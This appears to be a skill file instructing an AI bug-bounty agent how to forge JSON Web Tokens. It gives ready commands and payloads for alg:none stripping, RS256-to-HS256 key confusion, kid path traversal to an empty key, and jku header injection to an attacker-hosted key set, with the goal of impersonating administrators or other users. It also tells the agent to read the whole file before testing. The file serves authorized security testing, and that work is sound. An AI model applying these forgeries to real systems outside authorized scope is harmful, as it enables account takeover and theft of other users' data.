---
name: hunt-jwt-crypto
description: "Hunt JWT cryptographic failures — alg:none signature-stripping and RS256→HS256 key-confusion that let an attacker forge a token for any identity (e.g. an admin) without knowing a secret. Use when the app authenticates with a JSON Web Token (an `eyJ...` Bearer token in the Authorization header, a cookie, or a login response). This skill OWNS JWT signature/crypto forgery (alg:none, key confusion, kid/jku header injection); hunt-ato covers JWT as one ATO path, hunt-auth-bypass covers SSO/SAML token trust, hunt-api-misconfig covers non-crypto JWT handling. Critical when a forged token grants access to another user's data or an admin-only endpoint."
sources: hackerone_public
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


## Crown Jewel Targets

A JWT is `header.payload.signature`, each base64url. The signature is the only thing stopping you from editing the payload (your identity/role) and replaying it. It pays **High/Critical** when the verifier can be tricked into accepting a token you forged — so you become another user or an admin without their secret.

Two classic, generic verifier flaws:

- **`alg:none`** — the verifier trusts the token's own `alg` header. Set `alg:"none"`, drop the signature, edit the payload (e.g. `role:"admin"`, another user's `id`/`email`). A broken verifier skips signature checking.
- **RS256 → HS256 key confusion** — the token is signed RS256 (asymmetric). The RSA **public** key is, by definition, public. If the verifier lets you choose HS256, it will use that public key as the HMAC *secret* — which you also know. Sign an edited payload with HS256 using the public key and it validates.

## Attack Surface Signals

```
Login/token responses containing  "token":"eyJ..."   or  Set-Cookie: token=eyJ...
Authorization: Bearer eyJ...    on authenticated requests
A JWKS / public-key endpoint:   /.well-known/jwks.json, /jwks, public-key in the JS bundle
```

Decode the header (base64url the first segment). `"alg":"RS256"` → try key confusion. Any alg → always try `alg:none` first; it's free.

## Step-by-Step Hunting Methodology

**Never hand-encode base64 — use a purpose-built tool so encoding/signing is correct:** **jwt_tool** (`jwt_tool <token> -T` to tamper interactively, `-X a` for alg:none, `-X k -pk public.pem` for key confusion), Burp's **JWT Editor** extension, or a few lines of **PyJWT**.

**alg:none — become admin / another user**
```
header:    {"alg":"none","typ":"JWT"}
payload:   {"data":{"id":1,"email":"admin@target.example","role":"admin"}}
signature: (empty — keep the trailing dot:  header.payload. )
```
Some verifiers reject lowercase `none` but accept `None`/`NONE`/`nOnE` — try case variants.

**RS256 → HS256 key confusion — once you have the RSA public key**
```
1. Obtain the server's RSA public key as PEM. Sources: /jwks.json or
   /.well-known/jwks.json (convert the JWK to PEM), a public-key file in the JS
   bundle, or recover it from two captured tokens (e.g. jwt_tool / rsa_sign2n).
2. Re-sign an EDITED payload with HS256, using that PEM as the HMAC secret:
      jwt_tool <token> -X k -pk public.pem
   payload edit:  {"sub":"administrator"}   (or role:"admin" / another user's id)
```

**kid header injection — verifier loads the HMAC key from a FILE named by `kid`**
```
header:  {"alg":"HS256","kid":"../../../../../../../dev/null"}
secret:  ""     (contents of /dev/null = empty string → sign HS256 with an empty secret)
payload: {"sub":"administrator"}
```
Traverse out of the keys directory first. `kid` can also carry SQLi / command injection / SSRF if the key lookup hits a DB / shell / URL — same idea: `kid` is attacker-controlled and reaches a dangerous sink.

**jku / x5u header injection (RS256) — verifier fetches the public key from a URL in the token**
```
1. Host a JWKS containing a public key you control, on a server the verifier can reach.
2. Set the token's `jku` (or `x5u`) header to that URL and sign the edited payload
   with YOUR matching private key.
3. If the verifier allowlists jku hosts, chain an open-redirect or SSRF-reachable
   path on the target's OWN domain so the fetch resolves to your JWKS.
```

Match the `payload` shape to a REAL token from the app (decode one first) — keep its claim names, only change identity/role. A payload the app can't parse fails for the wrong reason and wastes the attempt.

## Payload & Detection Patterns

```bash
# Decode a real token first
jwt_tool eyJhbGciOiJSUzI1NiJ9...  -d
# Or base64url-decode the header segment
echo 'eyJhbGciOiJSUzI1NiJ9' | base64 -d

# alg:none
jwt_tool <token> -X a
# RS256 -> HS256 key confusion (public.pem = the RSA public key)
jwt_tool <token> -X k -pk public.pem
# kid -> file read for HMAC key (empty secret)
python3 -c "
import jwt
print(jwt.encode({'sub':'administrator'}, '', algorithm='HS256', headers={'kid':'../../../../../../dev/null'}))"
```

## Bypass Techniques

- **`alg` case variants** — `none`, `None`, `NONE`, `nOnE`.
- **Key confusion** — RSA public key used as an HMAC secret; the public key is public by definition.
- **`kid` header injection** — file path traversal to a known/empty file; also SQLi/CMDi/SSRF if the key lookup hits a DB/shell/URL.
- **`jku`/`x5u` header injection** — fetch the public key from an attacker-controlled JWKS URL; chain an open-redirect/SSRF if jku hosts are allowlisted.

## Common Root Causes

1. **Verifier trusts the token's own `alg` header** instead of a server-side allowlist (alg:none, key confusion).
2. **Public keys used as HMAC secrets** — no separation of asymmetric vs symmetric algorithms.
3. **Attacker-controlled `kid` reaches the filesystem/DB/URL** — unvalidated key-lookup input.
4. **No `jku`/`x5u` host allowlisting** — verifier fetches key material from arbitrary URLs.
5. **Missing `typ`/algorithm validation** — anything that isn't strictly pinned to one safe algorithm.

## Chains & Compositions

- **JWT forgery → IDOR/mass data access** (`hunt-idor`) — forge a token for another user's `id` and read their objects.
- **JWT forgery → privilege escalation** — forge `role:"admin"` and reach admin endpoints; the objective is cross-identity data access, not merely a 200 on your own account.
- **JWT forgery → SSRF** (`hunt-ssrf`) — `jku`/`kid` pointing at internal URLs makes the verifier fetch internal resources.
- **`hunt-ato`** — JWT forgery is one ATO path (own another user's session/identity).
- **`hunt-api-misconfig`** — non-crypto JWT mishandling (token in response, no expiry, etc.).

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


